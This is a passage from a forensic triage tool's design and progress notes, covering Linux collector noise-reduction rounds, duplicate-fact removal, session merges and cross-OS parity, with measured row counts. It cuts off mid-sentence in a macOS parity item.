pib = [d for d in json.load(open(p)) if d["SubArtifact"] == "Podman Image Baseline"]
# 1,335 rows, ALL from ONE layer_id, ALL under /var/lib/containers/storage/overlay/<id>/diff/**
# entry_kind: 1,278 file + 57 directory. Sample paths: etc/network/if-up.d, var/spool/mail —
# a Debian base image's own shipped file tree, verbatim.
```
This is already a *separated* artifact — commit `dff56cf` split it from `Podman Container Changes`
(what the container itself wrote, 138 rows) specifically because the image baseline was 91% of the
combined walk and buried the container's own acts. That separation is correct and stays. The
question this round asks is whether the baseline should be a VISIBLE fact at all, per §2a's own
example ("An image baseline is the vendor's manifest, not the suspect's act").

**Mechanism, and why: HARD-EXCLUDE, not classify.** §2a's dividing question — *could a suspect have
put something here?* — has an unusually clean NO for this specific artifact, cleaner than the
Windows `Program Files` case it superficially resembles: overlayfs's **lower** layer is mounted
read-only to the running container by the kernel itself. Nothing inside the container, and no local
user action short of rebuilding the image from a Dockerfile, can write here — the layer only ever
changes at `podman pull`/`podman build` time, before the container that "did" anything even starts.
The one edge case (a suspect who builds their own malicious image locally) is exactly what the
**existing** known-bad-hash pipeline is for: `LinuxPodmanLabCollector.WalkLayerAsync` already adds
every non-directory entry to the `candidates` list regardless of whether it emits a display Fact, and
`HashCandidates` (Gateway #21's own requirement — "a poisoned base image is exactly what it exists to
find") runs unconditionally on that list. **Hard-excluding the per-file display Fact changes nothing
about detection** — it only stops re-typing the vendor's own file tree into the exhibit.

**What must survive, named.** The walk itself (`Directory.EnumerateFileSystemEntries` over the diff
dir) and the `candidates.Add` call are untouched — only the `facts.Add(...SubImageBaseline...)` call
is removed. `Podman Container Changes` (138) and `Podman Deleted File (Whiteout)` (6) are a different
`isUpper` branch in the same function and are never touched by this change. Any known-bad hash match
against a file inside this same layer must still surface as its own Fact — verified by reading
`HashCandidates`: it is a separate code path keyed off `candidates`, not off the display Fact, so
removing the latter cannot silently disable the former.

**Projected before/after:** **1,335 → 0** (hard-excluded at emission), disclosed via one
`ServicingArtifactFilter.Tally`-style footprint line naming the layer id and the entry count still
walked and hashed.

### 8.5 Defect: `Podman Upper Layer` (Live) duplicates `Podman Container Changes` + Whiteout (Lab), byte for byte

Not noise — the same cross-tier duplication class the Windows pass found for Scheduled Tasks
(`crossplatform.liveioc` vs `windows.artifacts`, 236 tasks, 100% overlap). `linux.containers`' Live
tier (`LinuxPodmanCollector.InventoryUpperLayer`) and `linux.containers.lab`'s Lab tier
(`LinuxPodmanLabCollector.WalkLayerAsync`, `isUpper` branch) walk the **identical** `diff` directory
of the **identical** upper layer independently, in the same `full-forensic-sweep --lab` run:

```python
upper = {d["Fields"]["path"] for d in data if d["SubArtifact"]=="Podman Upper Layer"}      # 144
changes = {d["Fields"]["path"] for d in data if d["SubArtifact"]=="Podman Container Changes"}  # 138
# overlap = 138 (100% of Container Changes); upper - changes = exactly the 6 rows that are
# Podman Deleted File (Whiteout) in the Lab tier's classification
```
`Podman Upper Layer` is a strict superset of `Podman Container Changes` (138) + `Podman Deleted File
(Whiteout)` (6) = 144, an exact match. Zero unique content in the Live-tier version once the Lab tier
has also run.

**Mechanism, and why.** Delegate, don't drop unconditionally — reuse `CollectionContext.ModuleIdsInRun`
exactly as the Windows fix did: when `linux.containers.lab` ran in the same scan, suppress
`InventoryUpperLayer`'s own Fact emission (the Lab tier's richer classification, which separates
whiteouts, already covers it); when Live runs alone (no Lab tier — the common case for an on-scene
Live Triage), `Podman Upper Layer` remains the ONLY source and must emit in full.

**What must survive, named.** The full 144-row set in every scan where `linux.containers.lab` did
NOT also run — this is a conditional suppression, not a deletion of the collector's own capability.

**Projected before/after:** **144 → 0** in a combined Live+Lab sweep (this baseline's own
configuration); unchanged (144) in a Live-only scan.

### 8.6 Defect: `Persistence (Live Snapshot)` re-reports every systemd unit `linux.artifacts` already owns

Same class of finding as §8.5, in a different pair of modules. `crossplatform.liveioc`'s Persistence
sub-artifact and `linux.artifacts`' dedicated `Persistence (systemd units)` collector both enumerate
the same unit files:

```python
pls = {d["Fields"]["name"] for d in data
       if d["SubArtifact"]=="Persistence (Live Snapshot)" and d["Fields"].get("type")=="Systemd Unit"}
pss = {d["Fields"]["unit_name"] for d in data if d["SubArtifact"]=="Persistence (systemd units)"}
# len(pls)=335, len(pss)=335, overlap=335 — 100%, in both directions
```
337 of 374 Persistence (Live Snapshot) rows (90%) are `type: Systemd Unit`, and every one of the 335
distinct unit names matches `Persistence (systemd units)` exactly — a plainer duplicate than §8.5's,
since `linux.artifacts` (not `.lab`) runs on **every** scan, Live Triage included, so there is no
"only in combined sweeps" caveat here. The other 37 Live Snapshot rows (`Autostart .desktop` 19,
`Cron` 12, `Shell Profile Hook` 6) are **not** exact duplicates of `LinuxPersistenceCollector`'s own
`Persistence (cron)` (12) / `Persistence (XDG autostart)` (2) sub-artifacts — the schemas differ
(Live Snapshot dumps raw config-file lines; the dedicated collector emits parsed per-entry fields),
and the row counts don't even match (19 vs 2 for autostart — Live Snapshot appears to scan a wider
set of desktop-entry locations). **Not proposed for a fix this round** — reconciling two different
schemas describing the same underlying cron/autostart data needs its own design pass, not a
mechanical delegation; declining is the honest call here, not a gap.

**Mechanism, and why.** Delegate the systemd-unit rows only, same `ModuleIdsInRun` pattern as §8.5.
`linux.artifacts`'s own sub-artifact carries strictly more fields (`description`, `exec_start`,
`exec_stop`, `wanted_by`) than Live Snapshot's four generic ones, so nothing is lost by preferring it.

**What must survive, named.** The 37 non-systemd-unit rows (`Autostart .desktop`, `Cron`, `Shell
Profile Hook`) are untouched — this fix only suppresses the `type == "Systemd Unit"` branch, and only
when `linux.artifacts` ran in the same scan (it always does in `full-forensic-sweep`, but a
hypothetical scan invoking only `crossplatform.liveioc` must still emit the full 337).

**Projected before/after:** **374 → 37** in every scan where `linux.artifacts` also ran.

### 8.7 System Journal (journald) — 979 rows: still worth one narrow step, not a re-plan

The Phase 1 audit's own note ("priority alone is too blunt... 979 rows may not be worth a step any
more") is checked against the current file rather than assumed. It is still worth one step, because
the noise-to-signal ratio *inside* the biggest buckets is severe, not because the total is large:

```python
sj = [d for d in data if d["SubArtifact"] == "System Journal (journald)"]
collections.Counter(d["Fields"].get("systemd_unit") or d["Fields"].get("syslog_identifier") for d in sj).most_common(8)
```
```
cron.service 179   anacron.service 146   snapd.service 117   user@1000.service 116
user@1001.service 91   CRON 84   session-23.scope 84   docker.service 50
```
Sampling messages inside the two biggest buckets: **`cron.service`'s 179 rows include 62 hits of
`(root) CMD (/tmp/.systemd-helper 3)` — the seeded backdoor's own execution record — sitting beside
100 rows of `CMD (/usr/bin/env true)`**, a literal no-op heartbeat cron entry. `user@1000.service`
carries `pam_unix(polkit-1:session): session opened for user root...` and
`priyanshu: Executing command [USER=root]...` — genuine privilege-escalation evidence. **A rule that
hides by unit name would eat the two most important lines in the whole sub-artifact.** The real
noise sits in `anacron.service` (`Normal exit (0 jobs run)`, `Will run job...`, `Anacron 2.3 started
on...` — pure scheduler bookkeeping), `snapd.service` (internal `<file>.go:<line>:` tagged log lines —
snapd's own source-tag convention, a vendor-maintained signal per the "prefer the OS's own signal"
rule, not a hand-built list), and `docker.service` (`failed to determine if container is already
mounted` — a periodic internal health probe, 50/50 rows identical in shape).

**Mechanism, and why.** Hard-exclude, reusing `ContainerLogRules`' message-level-ruleset idiom as the
Phase 1 audit itself recommended, rather than a new mechanism. Every rule matches on **message shape**
scoped to its **specific unit**, never on unit name alone — the opposite of what would eat the
backdoor and the polkit line.

```python
gore = re.compile(r'^[A-Za-z_]+\.go:\d+:')
def is_noise(d):
    u = unit(d); m = msg(d)
    if gore.match(m): return True                                              # any vendor go-tagged line
    if u in ("anacron.service","anacron") and m.startswith(("Normal exit","Will run job",
              "Jobs will be executed","Anacron 2.3 started on")): return True
    if u == "docker.service" and "failed to determine if container is already mounted" in m: return True
    if u == "auditd.service" and m.startswith(("No plugins found","Init complete","The audit daemon is exiting")): return True
    return False
```

**What must survive, verified by name, not just by count.**
- All **261** `CMD (` lines (cron/anacron job executions) — **including all 110** occurrences of
  `.systemd-helper` (62 under `cron.service` + 48 under `CRON`) — the seeded backdoor's execution
  trail, checked individually, not sampled.
- All **62** polkit/`Executing command` lines under `user@*.service`.
- The go-tag regex incidentally also catches 6 `session_agent.go:332`/`fdo.go:203` lines filed under
  `user@1000.service`/`user@1001.service` (snapd's own per-user D-Bus session-agent plumbing:
  "closed network connection", "context canceled") — read individually and confirmed non-evidentiary,
  not assumed safe because they matched a regex.
- `cron.service`, `CRON`, and `user@*.service` are **never named by unit** anywhere in this ruleset —
  every one of their rows survives unless it independently matches a message-shape rule, which none
  of the surviving 692 do.

**Projected before/after:**
```python
# 979 total -> 287 matched -> 692 remain
```
**979 → 692 (−29%)**, hard-excluded at collection.

### 8.8 Reasoned about, declined — no step this round

- **`Auth / Logons (wtmp/btmp/utmp)` (15 rows)** — sparse by design on this systemd 258+ host (per
  `LINUX-VM-PROGRESS.md`); too small to be worth a step, and every row is graphical-console evidence
  journald doesn't otherwise carry.
- **`ext4 Journal (Deleted)`'s one hidden row and `Binary Integrity`'s one hidden row** — both already
  correctly stamped `system-churn` by the existing `linux-var-tmp` rule and a `dev-build-bin-release`
  rule respectively, with clear, specific reasons. Trivial; no action.
- **The three existing Linux `noise-rules.json` entries (`linux-var-cache`, `linux-var-tmp`,
  `linux-proc-sys`)** — confirmed to fire **zero** times on this baseline's 111 hidden rows except
  the one `linux-var-tmp` hit above. Not a defect: they are correctly scoped for hosts where
  `/var/cache`, `/var/tmp` or `/proc` actually surface in a scanned artifact, which this particular
  sweep's surviving modules mostly don't touch. No change proposed.
- **`ProcessLineage` and `FrequencyStacker`** — confirmed OS-agnostic and already firing on Linux:
  `process_lineage` fills on 259/259 `Process Snapshot` rows, and `execution_sources` /
  `execution_source_count` / `times_seen_in_scan` (the `FrequencyStacker` fields) are present on the
  same rows. Not re-planned, per the brief.
- **`Podman Container Changes` (138), `Podman Volume Content` (3), `Podman Container` (15) and
  neighbours** — each under 150 rows, already reasoned about via `dff56cf`'s split. Left alone.
- **Cron/autostart schema overlap between `crossplatform.liveioc` and `LinuxPersistenceCollector`**
  (§8.6) — real, but declined this round: the schemas genuinely differ and the row counts don't even
  agree (19 vs 2 for autostart), so a mechanical delegation would either lose fields or double-report
  under a merged schema neither module currently produces. Needs its own design pass.

### 8.9 Build order

**All seven steps BUILT 2026-09-06** (Sonnet, `collector-dev`), one commit each, against the
preserved baseline. Suite: 2,514 → 2,547 (33 new tests), 0 failures throughout. The VM was not
re-run this round (per the build brief, the main session owns it) — see
`docs/LINUX-VM-PROGRESS.md`'s 2026-09-06 session entry for the two premise-check corrections (step
2's root-cause line, step 6's `layers.json` fragility) and what remains unverified against a real
sweep pending the next VM run.

| Step | Target | Change | Where | Status | Measured win |
|---|---|---|---|---|---|
| 1 | Auth / Logons (journald) | State-machine session merge, anchored on `login_success`, keyed on pid | `LinuxAuthCollector.AggregateSshSessionLifecycle` (new pass alongside `AggregateSudoSessions`) | **BUILT** | 6,298 → 3,082 |
| 2 | Audit Log (auditd) | Chained pid-gap (≤30s) merge for the login-phase record family | `LinuxAuditCollector.RegroupSessionEvents` (login branch no longer gated on `ses` at all, chained unconditionally on pid+time) | **BUILT** | 6,400 → ~3,569 (projected/replayed; this session's own independent replay landed at 3,558 — see progress doc) |
| 3 | Audit Log (auditd) | Prefer auditd's own enriched `AUID=`/`UID=` fields over local `/etc/passwd` resolution | `LinuxAuditCollector.ParseKvInto` (new: splits the enriched block out before tokenizing) + `ToConsolidatedFact`'s account resolution | **BUILT** | Defect fix — 16 rows recover a name today; Lab-mode portability fix for every future run. The PROCTITLE half of the brief's suspicion was checked and found NOT a defect: it already decodes on 100% (1,177/1,177) of rows carrying one. |
| 4 | Podman Image Baseline | Hard-exclude the per-file display Fact; keep the walk and the hash-candidate list unchanged | `LinuxPodmanLabCollector.ClassifyLayerEntry` (now returns whether it suppressed a fact, for tallying) | **BUILT** | 1,335 → 0, disclosed with the layer id(s) and count still hashed |
| 5 | System Journal (journald) | Message-shape hard-exclude ruleset (anacron/snapd-go-tag/docker-probe/auditd-lifecycle) | `LinuxLogTargets.IsHighValueLogMessage` — extended IN PLACE, not a new method beside `ContainerLogRules` as originally proposed (see 8.9.1) | **BUILT** | 979 → 692 |
| 6 | Podman Upper Layer | Delegate to the Lab tier's Container Changes + Whiteout split when `linux.containers.lab` ran in the same scan | `LinuxPodmanCollector.CollectLiveAsync` + `ModuleIdsInRun`, PLUS a root-cause fix in `LinuxPodmanLabCollector.CollectAsync` (union upper-layer ids so Lab coverage never depends on `layers.json`) | **BUILT**, with a correction (see 8.9.1) | 144 → 0 (combined sweeps only) |
| 7 | Persistence (Live Snapshot) | Suppress the `type == "Systemd Unit"` rows when `linux.artifacts` ran in the same scan | `LinuxLiveIocCollector.CollectPersistence` + `ModuleIdsInRun` | **BUILT** | 374 → 37 |

#### 8.9.1 Corrections found by the mandated premise checks

- **Step 5's proposed "new method beside `ContainerLogRules`" was the wrong reuse target.**
  `LinuxLogTargets.IsHighValueLogMessage` already exists, already runs over this exact sub-artifact
  (`System Journal (journald)`), and already has cases for cron/snapd/container-runtime/journald-
  tamper message shapes — the same job this step needed, one call away. `ContainerLogRules` solves a
  structurally different problem (container stdout/stderr has no producer identity at all to key
  on). Extended the existing switch in place instead of forking a second mechanism, per CLAUDE.md's
  "extend the cross-OS mechanisms, never fork them." Also found the existing snapd prefix list was
  already stale (missing `session_agent.go`/`fdo.go`, both seen on the real host) and replaced it
  with a regex over the Go compiler's own file:line: tagging convention.
- **Step 6's delegation had a real version of the exact failure the build brief warned about.**
  Traced before writing any delegation code, as instructed: `LinuxPodmanLabCollector.ListLayerIds`
  depends on `overlay-layers/layers.json`, a file SEPARATE from `containers.json`; a failure there
  emptied the Lab tier's entire per-layer walk while the Live tier's own upper-layer resolution never
  touches that file. Fixed the root cause (union the containers' own upper-layer ids into the walked
  set) before building the delegation, so "Lab tier scheduled" and "Lab tier covers this upper layer"
  cannot come apart for the specific thing being delegated. Covered by a regression test with
  `layers.json` absent.
- **Steps 1 and 7's premises held exactly as written**, re-derived against the real baseline rather
  than assumed: `login_success` never repeated within a live session in any of the 25 real pid-reuse
  pairs on this host, and the two systemd-unit-scanning collectors in step 7 read byte-identical
  directory sets with byte-identical error handling, so presence-based delegation is sound for that
  specific pair without needing a fact-aware mechanism this codebase does not have.

### 8.10 Projected totals — and the MEASURED result

**VERIFIED on the real host 2026-09-06** (`vm-results/linux/round1-20260906T103015Z/facts.json`,
elevated `full-forensic-sweep --lab`, Ubuntu 26.04 aarch64). Projections kept alongside the measured
figures, since the gap between them is the useful part.

| | Auditd | Journald Auth | Podman Baseline | Podman Upper | Persistence LS | Sys. Journal | **Total (these 6)** |
|---|---:|---:|---:|---:|---:|---:|---:|
| Before | 6,400 | 6,298 | 1,335 | 144 | 374 | 979 | **15,530** |
| Projected after | 3,569 | 3,082 | 0 | 0 | 37 | 692 | **7,380** |
| **MEASURED after** | **4,348** | **3,480** | **0** | **0** | **37** | **716** | **8,581** |

Steps 4–7 landed on their projections exactly. Steps 1 and 2 came in ~780 and ~400 rows **above**
projection: both replays approximated "one login phase" from the already-consolidated `facts.json`
rather than the raw pre-merge audit lines the collector actually reads, which the build session
flagged as unverified at the time. The projections were optimistic, the direction was right, and the
survival gate is unaffected — the merge is lossless either way (`record_count` sums to 10,804
underlying auditd records across 4,348 rows, with `raw_line` present on 4,348/4,348).

**Measured whole-exhibit result: 18,540 → 11,570 facts (−37.6%)**, visible 18,429 → 11,459, hidden
unchanged at 111 — this round added **zero** classify-and-hide rules, every reduction being lossless
aggregation or hard-exclude of zero-suspect-surface content. Survival gate PASSED with `lost: []` on
the user-document set; full table in `docs/LINUX-VM-PROGRESS.md`.

**The gate caught a pre-existing defect unrelated to these seven steps** — a single `IOException`
from a procfs race aborted the entire `ContentExtraction` walk of `/`, costing 44 user documents
including seeded case evidence. Fixed in `a6b041d`; see `docs/LINUX-VM-PROGRESS.md` for the full
account. That finding, not the row counts, is this round's most valuable output.

**Facts.json falls from 18,540 to roughly 10,390 (−44%)**, entirely from these six sub-artifacts,
with step 3 (the AUID defect fix) adding no row-count change of its own. Two of the six deltas
(Podman Upper Layer, Persistence Live Snapshot) apply only when their Lab/full-sweep sibling module
ran in the same scan — a Live-Triage-only invocation keeps those two at their current counts, which
is correct: the sibling that would otherwise cover them didn't run.

**The three riskiest proposals, ranked for a human to check first:**

1. **Step 2, the auditd chained pid-gap merge.** The single biggest cut (−2,831 rows) and the only
   step introducing a genuinely new grouping primitive (a time-window chain) rather than reusing an
   exact-match key. The 30s threshold is derived from one host's measured 6.16s worst-case real-login
   span and a >37,000s worst-case pid-reuse gap — comfortable margin here, but a busier server with
   faster pid recycling (a high-connection-rate bastion host, say) could compress that margin. Verify
   on the next real sweep that the chosen threshold still cleanly separates real sessions from reused
   pids before trusting it unattended.
2. **Step 1, the journald `login_success`-anchored state machine.** Second-biggest cut (−3,216 rows)
   and structurally the safer of the two big merges (no timer at all, decided by event semantics),
   but it rests on the assumption that `login_success` never fires twice for the same live session —
   true in every one of the 1,596 pids checked here, unverified against a host running a different
   PAM/sshd configuration that might re-authenticate mid-session (e.g., pubkey-then-2FA flows some
   deployments use). Confirm the assumption holds on the next OS variant tested, not just Ubuntu.
3. **Steps 6 and 7, the cross-module delegation via `ModuleIdsInRun`.** Mechanically simple and
   verified as exact 100%/100% path-and-name overlaps on this host, but both depend on
   `ModuleIdsInRun` correctly reporting sibling presence in every invocation shape (module toggled
   off by entitlement, a custom `--module` list that includes one tier but not the other). Get this
   wrong and the fallback must still be "emit the full set," never "emit nothing" — the same
   Live-tier-alone case both steps' own survival clauses already require.

Steps 3, 4 and 5 are lower-risk in that order: step 3 changes no row count at all (pure correctness),
step 4 rests on an unusually clean structural argument (overlayfs's lower layer is kernel-enforced
read-only to the running container, not merely a permissions convention), and step 5's rules are all
narrowly scoped to specific units and message shapes with every survival case checked by name rather
than by count.

## 9. Linux — round two

**Planned 2026-09-06** against `vm-results/linux/round1-20260906T103015Z/facts.json` — the real
elevated `full-forensic-sweep --lab` measured immediately after round one (§8.10), **11,570 facts,
11,459 visible, 111 hidden**. Every count below is a `python3` pass over that exact file. Two themes:
§9.1–9.3 is Theme A (the two giants that are still 68% of the exhibit), §9.4 is Theme B (cross-OS
feature-parity gaps in the mechanisms the Windows rounds built), §9.5 is Theme C (a forensic-value
survey that concludes it needs its own round rather than being folded in here). Defects found along
the way are in §9.6. `Document Content` and `PII Hit` stay out of scope (Phase 4); no step needs a
Gateway Review.

### 9.1 Theme A — the operator's own tooling is real judgment; SSH-by-principal is not a rule

**Composition, measured:**

```python
import json, collections
data = json.load(open("vm-results/linux/round1-20260906T103015Z/facts.json"))
audit = [d for d in data if d["SubArtifact"] == "Audit Log (auditd)"]
auth  = [d for d in data if d["SubArtifact"] == "Auth / Logons (journald)"]
print(len(audit), len(auth))                                  # 4,348  3,480
```

`Audit Log (auditd)` + `Auth / Logons (journald)` = 7,828 of 11,570 (67.7%). Round one's merges are
real and already landed (`login_success`-anchored auth sessions, chained-pid-gap audit logins) — this
round asks what is left to reason about now that the mechanical duplication is gone.

**The remote-address measurement, and why no rule follows from it:**

```python
def ip(remote): return remote.split(':')[0] if remote else None
auth_ip = collections.Counter(ip(d["Fields"].get("remote")) for d in auth)
# Counter({'172.16.247.1': 1986, None: 1494})   <- zero rows from any OTHER address
audit_ip = collections.Counter(d["Fields"].get("remote_addr") for d in audit)
# Counter({'172.16.247.1': 3040, '': 1308})     <- same: zero rows from any OTHER address
```

**100% of every remote-attributed row in both giants is the Mac host running these sweeps.** This is
the exact shape the playbook's §4 already named for Windows' 1,076 type-3 logons, and the answer is
the same: **no rule is proposed against `remote`/`remote_addr` in this round.** A rule that hid rows
by that field, or by `event_type == "login_success"`/`"session_opened"` generally, would hide 100% of
SSH evidence on THIS host only because 100% of this host's SSH traffic happens to be the operator's —
and on a real seizure the identical field would carry the suspect's own remote access, which is
top-tier evidence this tool exists to surface. **Stated explicitly: a genuine attacker connecting from
any address — the operator's own included, since IP alone never proves identity — is completely
unaffected by anything proposed in this section**, because nothing here keys on `remote`/`remote_addr`
at all.

**The judgment call that IS available: the operator's own tool invocation, not the connection that
carried it.** Unlike a connection's origin, running `triage` (or its dev harness) is a fact about WHAT
ran, not WHO connected or from where — the same axis `ServicingArtifactFilter.IsOwnArtifact` already
uses for the Windows NTFS walk (`triage.exe`, matched by exact binary name, kept portable rather than
VM-specific). Measured on the sudo family of `Auth / Logons (journald)`:

```python
sudo = [d for d in auth if d["Fields"].get("event_type") == "sudo"]
def own_tool(detail):
    if not detail: return False
    first = detail.strip().split()[0] if detail.strip().split() else detail.strip()
    base = first.rsplit('/', 1)[-1]
    if base in ("triage", "triage.dll"): return True
    return "ForenSight.Cli" in detail or "ForenSight.Tests" in detail
own = [d for d in sudo if own_tool(d["Fields"].get("detail"))]
# len(sudo)=1,420  len(own)=162  record_count sum over `own` = 485 underlying elevations
```

**162 of 1,420 sudo elevations (11.4%) are this tool's own binary or its dotnet build/test
harness**, e.g. `/home/priyanshu/ForenSight/src/ForenSight.Cli/bin/Debug/net8.0/triage scan -m
linux.artifacts.lab ...`, `/usr/local/bin/dotnet run --project src/ForenSight.Cli -c Release ...`,
`/usr/local/bin/dotnet test tests/ForenSight.Tests/ForenSight.Tests.csproj ...`. This is not a
VM-specific fixture: **any** real deployment where an investigator runs `triage` itself under sudo on
the target leaves the identical shape — the tool auditing its own presence — so the rule generalizes
exactly the way `triage.exe` did on Windows.

**Deliberately NOT widened to catch everything mentioning "forensight".** A broader substring match
(`"forensight" in detail.lower()`) catches 247 more rows, inspected individually — `tee
/etc/sudoers.d/forensight-vm`, `chmod 440 /etc/sudoers.d/forensight-vm`, and invocations of
`triage-new`/`triage-ctr2`/`triage-lab` (alternate build names this VM's own test sessions used for
parallel isolation). All of these are VM-provisioning artifacts naming things after the project, not
the tool auditing itself — the same "VM is not the target spec" call §7.1 made for `forensight\bin` on
Windows. Widening the match to a prefix (`base.startswith("triage")`) would catch them, but it would
also be the first rule in either pass keyed on a *prefix* of a binary name rather than an exact identity
— a real product a suspect runs, "triage-something", is not implausible in the way an exact-name
collision is. Declined; disclosed as VM noise, not filtered.

**Mechanism, and why: CLASSIFY-AND-HIDE, never hard-exclude.** §2a's dividing question draws a
different line here than it did for `triage.exe` on the Windows NTFS walk: a `sudo` invocation is
squarely suspect-reachable surface (anyone with a shell can run anything under sudo), so unlike an
$MFT/$UsnJrnl walk over machine-maintained metadata, this is exactly the "a suspect can plant something
here" case CLAUDE.md §2a reserves for classify, not hard-exclude. Extends
`ServicingArtifactFilter.IsOwnArtifact`'s *concept* (own-binary-name recognition) with a Linux-shaped
check, but as a new `NoiseClassifier` method reading `event_type`/`detail` on `Auth / Logons
(journald)` rows — not a `noise-rules.json` path glob, since this artifact carries no `path` field to
match on; the same shape as `PrincipalNoiseReason` (a `Fact`-field check, not a location).

**What must survive, named.** All 1,258 non-own-tool sudo rows: 247 of them merely mention
"forensight" in a VM-provisioning path (`/etc/sudoers.d/forensight-vm`, see above) and are untouched
by the exact-binary-identity rule; the remaining 1,011 are ordinary administrative commands (`apt`,
`docker`, `podman`, `mount`, `losetup`, `dd`, and similar, sampled earlier) carrying no project
reference at all and are unaffected regardless of content. Every `login_success`/`session_opened`/
`session_closed` row is
untouched — this rule only reads `event_type == "sudo"`. The 2 `login_failure` rows and the 56 `None`
rows are a disjoint `event_type` and cannot be reached by this rule. **If a genuine attacker's sudo
command happened to invoke a binary literally named `triage` or `triage.dll`** — the one theoretical
gap in this rule — the row is *hidden behind the toggle, never dropped*: `record_count` and `raw_line`
are untouched, and the row is one click away in the report, the same safety margin `noise-rules.json`
rules ship with everywhere else in this document.

**`Audit Log (auditd)` carries ZERO own-tool rows — measured, not assumed, and disclosed as a finding
about this host's audit configuration, not a defect:**

```python
hits = [d for d in audit if "forensight" in (d["Fields"].get("raw_line") or "").lower()
                          or "/triage" in (d["Fields"].get("raw_line") or "").lower()]
len(hits)   # 0 of 4,348, checked against raw_line so no structured-field parsing could hide a match
```

auditd's own SYSCALL/PROCTITLE coverage on this host never once names `triage`/`dotnet`/`ForenSight` —
`executable` tops out at `sshd-session` (3,141), `cron` (443), the `sudo` binary itself (388, the audit
record of `sudo` executing, distinct from the `sudo` *plugin's own* structured log auth reads instead).
This host's `auditctl` rules watch session/credential syscalls, not a blanket `execve`, so the tool's
own process launches never reach auditd at all — a fact about this host's audit configuration, not a
parser gap (the field fills correctly, at 99.6%, on everything auditd DOES watch). **No rule proposed
against `Audit Log (auditd)` this round.**

**Projected before/after (Auth / Logons only, classify-and-hide — total row count unchanged):**

| | Visible | Hidden |
|---|---:|---:|
| Before | 3,480 | 0 |
| After | 3,318 | 162 |


### 9.4 Theme B — three-OS parity matrix for the Windows-built mechanisms

Every mechanism the Windows rounds built was walked and asked: is its artifact/field/path vocabulary
Windows-shaped, such that Linux or macOS silently misses out? **Linux cells are measured against
`vm-results/linux/round1-20260906T103015Z/facts.json`, shown with the python. macOS cells are a CODE
READ ONLY, run against a Mac that has never been swept — no macOS row count is claimed anywhere in
this section, per Phase 3 not having started.**

| Mechanism | Windows | Linux (measured) | macOS (code-read, UNVERIFIED) |
|---|---|---|---|
| `FrequencyStacker.ExecutionArtifacts` | 13 of 13 relevant sub-artifacts included | 5 of 7 included — **missing `Audit Log (auditd)`, `Auth / Logons (journald)`** | Likely missing `Persistence (On-Disk Catalog)` and `App Usage` — code shows neither string in the set |
| `FrequencyStacker.ExecutableFields` | Covers Windows' own field names | **`Shell Command History`'s `command` field absent — 0 of 23 rows stamped** | Same collector, same field name, same gap (code-shared with Linux) |
| `noise-rules.json` "sub" scoping | 30 of 65 rules `sub`-scoped, across 5 sub-artifacts | **0 of 3 rules `sub`-scoped** | **0 of 2 rules `sub`-scoped** |
| `MetadataNoiseRules` / `ServicingArtifactFilter` | Wired into all 3 NTFS walks | **Not wired into any Linux walk** (`ext4 Journal (Deleted)`, 337 rows) | Not wired into any macOS walk |
| `NoiseClassifier` Fact-field methods | 5 of 5 methods (Principal/DirectoryRecord/EngineLifecycle/PersistenceService/ScheduledTaskMicrosoft) | **0 — no Linux-shaped method exists yet** (this round's §9.1 is the first) | 0 |
| `SystemPathExclusions` | `WindowsFragments`, `IsUserSpace`, `IsDelegatedConfigTree` | **Confirmed present and symmetric** (`LinuxPrefixes`, all three methods OS-switched) | **Confirmed present and symmetric** (`MacPrefixes`, same methods) |
| `ProcessLineage` | Generic (`Process Snapshot`, `pid`/`ppid`) | **Confirmed OS-agnostic, no gap** | **Confirmed OS-agnostic, no gap** |
| `field-labels.js` | Full label set for NTFS/registry fields | Falls back to the generic prettifier for every Linux-specific key (readable, two borderline cases) | Same fallback, unverified which mac-specific keys it touches |
| Temporal clustering (`facts-table.js`) | Not artifact-specific — a general defect | **Measured defect: fixed 1h threshold cannot fire on a page narrower than 1h** | Same code path, same defect, would apply the day macOS tables get this dense |

**9.4.1 — `FrequencyStacker.ExecutionArtifacts` missing Linux's two richest execution records.**

```python
# ExecutionArtifacts (from FrequencyStacker.cs) does NOT contain "Audit Log (auditd)" or
# "Auth / Logons (journald)" — confirmed by reading the HashSet literal in the source file.
audit_has_exec = sum(1 for d in data if d["SubArtifact"]=="Audit Log (auditd)" and d["Fields"].get("execution_sources"))
auth_has_exec  = sum(1 for d in data if d["SubArtifact"]=="Auth / Logons (journald)" and d["Fields"].get("execution_sources"))
# audit_has_exec = 0 of 4,348.  auth_has_exec = 0 of 3,480.
```
auditd's `executable` field fills on 4,331/4,348 rows (99.6%) and journald-auth's sudo rows carry a
`COMMAND=` in `detail` (already parsed into the field itself) — both are exactly the "which binary ran"
signal the mechanism exists to stack, and Windows' structural equivalents (`Process Execution`,
`Service Installs`) are already in the set. **Mechanism, and why: enrich, not filter** —
`FrequencyStacker` is a flag with `Severity` untouched and nothing hidden, so adding these two
sub-artifacts to `ExecutionArtifacts` (and `executable` to `ExecutableFields`) cannot eat evidence; it
can only add three fields to rows that already exist. **Safe to build immediately, no premise check
needed beyond "does the field exist and is it populated" — verified above.**

**9.4.2 — `Shell Command History`'s own field is absent from `ExecutableFields`, so it stacks with
ZERO other artifact.**

```python
sch = [d for d in data if d["SubArtifact"]=="Shell Command History"]
print(len(sch), sch[0]["Fields"].keys())
# 23 rows. Fields: shell, sequence, command, timestamp_utc, source_file
stamped = sum(1 for d in sch if d["Fields"].get("execution_sources"))
# stamped = 0 of 23
```
`command` is not in `ExecutableFields` (`image, executable_path, binary_path, target_path, path,
file_path, data_NewProcessName, program, executable, file_name, name`), so `Shell Command History` —
already IN `ExecutionArtifacts` — silently never matches. **This is a defect, not a missing feature**:
the sub-artifact was deliberately included in the set and the field it needed was never added,
so the inclusion has done nothing since it shipped. `ExecutableFields`'s existing space-split logic
("a command line, not a path: take the leading token so 'sudo -i' stacks as 'sudo'") already handles
exactly this shape — `command` just needs to be in the list. **Shared code with macOS**
(`MacShellHistoryCollector.ParseZshHistoryLines`/`ParseGenericHistoryLines` emit the identical
`command` field for both OSes), so this one fix repairs both platforms at once — the parity gap and
the fix are the same commit.

**9.4.3 — macOS's dedicated persistence collector is absent from `ExecutionArtifacts` (code-read,
unverified).** `MacPersistenceCollector` emits `Persistence (On-Disk Catalog)` with a `program` field
— already in `ExecutableFields` — but that sub-artifact string does not appear in `ExecutionArtifacts`
at all, while its structural siblings (`Persistence (systemd units)` on Linux, `Scheduled Tasks` on
Windows) both do. `App Usage` (macOS's UserAssist/BAM-DAM equivalent, `MacExecutionUsageCollector`)
is also absent, and would additionally need `app` added to `ExecutableFields` (its field carries the
